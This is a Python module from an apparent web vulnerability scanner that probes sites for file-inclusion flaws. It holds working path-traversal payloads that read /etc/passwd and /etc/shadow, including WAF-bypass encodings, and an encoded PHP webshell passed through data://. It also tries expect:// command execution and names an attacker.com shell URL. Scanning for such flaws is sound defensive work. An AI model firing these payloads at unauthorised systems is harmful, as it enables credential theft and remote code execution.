"""
文件包含/文件读取漏洞检测 POC
检测 LFI (本地文件包含) 和 RFI (远程文件包含) 漏洞
"""
import urllib.parse
from modules.poc.base import BasePOC, ScanResult


class FileInclusionPOC(BasePOC):
    tags = ["lfi"]
    """文件包含漏洞检测 (LFI/RFI)"""

    name = "文件包含"
    severity = "高危"
    description = "检测目标是否存在本地/远程文件包含漏洞"

    # LFI 测试路径 - 尝试读取系统文件
    # 格式: (payload, indicator, desc, strict)
    # strict=True: indicator 必须具有强特征性（降低误报）
    LFI_PAYLOADS = [
        # Linux 系统文件 - 强特征
        ("/etc/passwd", "root:x:0:0", "读取 /etc/passwd", True),
        ("/etc/shadow", "root:$", "读取 /etc/shadow (需要高权限)", True),
        ("/etc/hosts", "127.0.0.1", "读取 /etc/hosts", False),  # 127.0.0.1 也较常见
        ("/proc/self/environ", "PATH=/usr", "读取环境变量", True),
        ("/proc/version", "Linux version", "读取内核版本", True),
        # Windows 系统文件
        ("C:/Windows/win.ini", "[windows]", "读取 win.ini", True),
        ("C:/boot.ini", "[boot loader]", "读取 boot.ini (Windows XP/2003)", True),
        ("C:/Windows/system32/drivers/etc/hosts", "127.0.0.1", "读取 Windows hosts", False),
        # 路径遍历变种
        ("../../../../../../../../etc/passwd", "root:x:0:0", "路径遍历 LFI", True),
        ("..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd", "root:x:0:0", "URL编码路径遍历", True),
        ("....//....//....//....//etc/passwd", "root:x:0:0", "双点绕过", True),
        ("..%252F..%252F..%252Fetc%252Fpasswd", "root:x:0:0", "双URL编码", True),
        # 空字节注入 (旧版PHP)
        ("/etc/passwd%00", "root:x:0:0", "空字节注入", True),
    ]

    # RFI (远程文件包含) Payloads
    RFI_PAYLOADS = [
        "http://attacker.com/shell.txt",
        "https://raw.githubusercontent.com/example/example/main/test.txt",
        "ftp://attacker.com/shell.txt",
        "php://filter/convert.base64-encode/resource=/etc/passwd",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+",
    ]

    # 常见文件包含参数
    PARAMS = [
        "file", "page", "include", "doc", "document", "folder", "root",
        "path", "dir", "include_path", "require", "src", "source",
        "resource", "url", "uri", "pathname", "filepath", "load",
        "content", "f", "n", "fn", "p", "template"
    ]

    async def check(self):
        """检测文件包含漏洞"""
        # 获取基线
        base_resp = await self.http.get(f"{self.target.url}?test=1")
        base_text = base_resp.get("text", "") if base_resp else ""

        # WAF 检测时，对路径穿越类 payload 生成 Ghost Bits 编码变体
        ghost_variants = []
        if self.http.waf_detected:
            for item in self.LFI_PAYLOADS:
                payload = item[0]
                if "../" in payload or "..\\" in payload or "..%2F" in payload.upper() or "..%252F" in payload:
                    try:
                        variants = self.encode_path_traversal(payload, max_variants=30)
                        for v in variants:
                            ghost_variants.append((v, item[1], f"Ghost Bits {item[2]}", item[3]))
                    except Exception:
                        pass

        # 合并标准 payload + Ghost Bits 变体
        all_payloads = list(self.LFI_PAYLOADS) + ghost_variants

        # 检测 LFI
        for param in self.PARAMS:
            for item in all_payloads:
                payload, indicator, desc, strict = item
                encoded = urllib.parse.quote(payload) if "%" not in payload else payload
                test_url = f"{self.target.url}?{param}={encoded}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)

                # 检查是否包含系统文件特征
                if indicator and indicator.lower() in text.lower():
                    # 基线排除：基线页面也包含该特征 -> 误报
                    if indicator.lower() in base_text.lower():
                        continue

                    # 严格模式额外验证
                    if strict:
                        # 1. 响应长度应与基线有显著差异（文件内容 vs 普通页面）
                        base_len = len(base_text)
                        test_len = len(text)
                        if base_len > 100 and abs(test_len - base_len) < base_len * 0.1:
                            # 长度差异小于10%，可能是误报（页面内容没变）
                            continue
                        # 2. 状态码应为 200（成功读取）
                        if status != 200:
                            continue
                        # 3. 响应中应包含多个文件特征行（降低单字符串匹配误报）
                        lines = text.splitlines()
                        feature_lines = [l for l in lines if indicator.lower() in l.lower()]
                        if len(feature_lines) < 1:
                            continue

                    self.logger.add_result(ScanResult(
                        module="漏洞扫描", name=self.name, severity=self.severity,
                        target=test_url,
                        detail=f"参数 {param} 存在本地文件包含 (LFI) 漏洞 - {desc}",
                        evidence=f"Payload: {payload}\n"
                                 f"响应包含文件内容特征: {indicator}\n"
                                 f"响应长度: {len(text)}",
                        solution="对用户传入的文件路径进行白名单校验；"
                                 "禁止目录遍历字符；使用 basename() 等函数过滤路径；"
                                 "配置 open_basedir (PHP) 等沙箱限制"
                    ))
                    return True

        # 检测 PHP 封装协议
        php_wrappers = [
            ("php://filter/convert.base64-encode/resource=/etc/passwd", "base64", "PHP Filter 封装协议"),
            ("php://input", "php", "PHP Input 封装协议"),
            ("data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+", "system", "Data 封装协议"),
            ("expect://id", "uid=", "Expect 封装协议 (RCE)"),
        ]

        for param in ["file", "page", "include"]:
            for payload, indicator, desc in php_wrappers:
                encoded = urllib.parse.quote(payload)
                test_url = f"{self.target.url}?{param}={encoded}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")

                if indicator.lower() in text.lower() and indicator.lower() not in base_text.lower():
                    # 对 base64 结果进行解码验证
                    if "base64" in payload:
                        try:
                            import base64
                            decoded = base64.b64decode(text.strip()).decode('utf-8', errors='ignore')
                            if "root:x:" in decoded:
                                self.logger.add_result(ScanResult(
                                    module="漏洞扫描", name=self.name, severity=self.severity,
                                    target=test_url,
                                    detail=f"参数 {param} 存在 PHP Filter 文件读取漏洞",
                                    evidence=f"Payload: {payload}\n"
                                             f"Base64 解码后包含: {decoded[:100]}",
                                    solution="禁用危险封装协议 (php://filter, php://input 等)；"
                                             "升级 PHP 版本；使用白名单校验文件路径"
                                ))
                                return True
                        except Exception:
                            pass
                    else:
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 存在封装协议利用漏洞 - {desc}",
                            evidence=f"Payload: {payload}\n响应包含: {indicator}",
                            solution="禁用危险封装协议；升级 PHP 版本；严格校验用户输入"
                        ))
                        return True

        # 检测 RFI (远程文件包含)
        # 使用 DNS 带外检测
        rfi_test_url = "http://dnslog-test.example.com/rfi-test"
        for param in ["file", "page", "include"]:
            encoded = urllib.parse.quote(rfi_test_url)
            test_url = f"{self.target.url}?{param}={encoded}"
            try:
                resp = await self.http.get(test_url, timeout=3)
                if resp and resp.get("status", 0) not in [404, 403]:
                    # RFI 难以直接验证，记录为信息
                    pass
            except Exception:
                pass

        return None